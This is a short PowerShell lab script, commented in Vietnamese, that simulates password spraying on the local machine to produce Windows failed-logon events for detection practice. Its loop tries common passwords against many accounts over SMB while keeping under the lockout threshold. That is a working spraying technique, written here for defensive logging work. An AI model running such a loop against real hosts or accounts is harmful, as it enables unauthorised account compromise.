# Mô phỏng T1110.003 Password Spraying. CHỈ chạy trên máy lab, PowerShell (Administrator).
# Sinh ra: 20 x 4625 (10 tài khoản x 2 mật khẩu sai), Sub_Status 0xC000006A, Logon Type 3.
# Mỗi tài khoản chỉ bị thử 2 lần (< ngưỡng khóa 10), các tài khoản xuất hiện xen kẽ.

# A. Tạo 10 tài khoản thử nghiệm (gõ một mật khẩu khác hai mật khẩu sai ở bước B)
$secure = Read-Host "Mat khau cho user test" -AsSecureString
1..10 | ForEach-Object { New-LocalUser -Name ("spray{0:00}" -f $_) -Password $secure -PasswordNeverExpires | Out-Null }

# B. Mỗi vòng: một mật khẩu sai thử lên cả 10 tài khoản, nghỉ 20 giây rồi sang mật khẩu tiếp theo
foreach ($p in "Summer2026!","Welcome123") {
  1..10 | ForEach-Object {
    $u = "spray{0:00}" -f $_
    cmd /c "net use \\127.0.0.1\IPC$ /user:$u $p" 2>&1 | Out-Null
    cmd /c "net use \\127.0.0.1\IPC$ /delete" 2>&1 | Out-Null
  }
  Start-Sleep 20
}

# Dọn dẹp khi xong lab (tùy chọn):
# 1..10 | ForEach-Object { Remove-LocalUser -Name ("spray{0:00}" -f $_) }
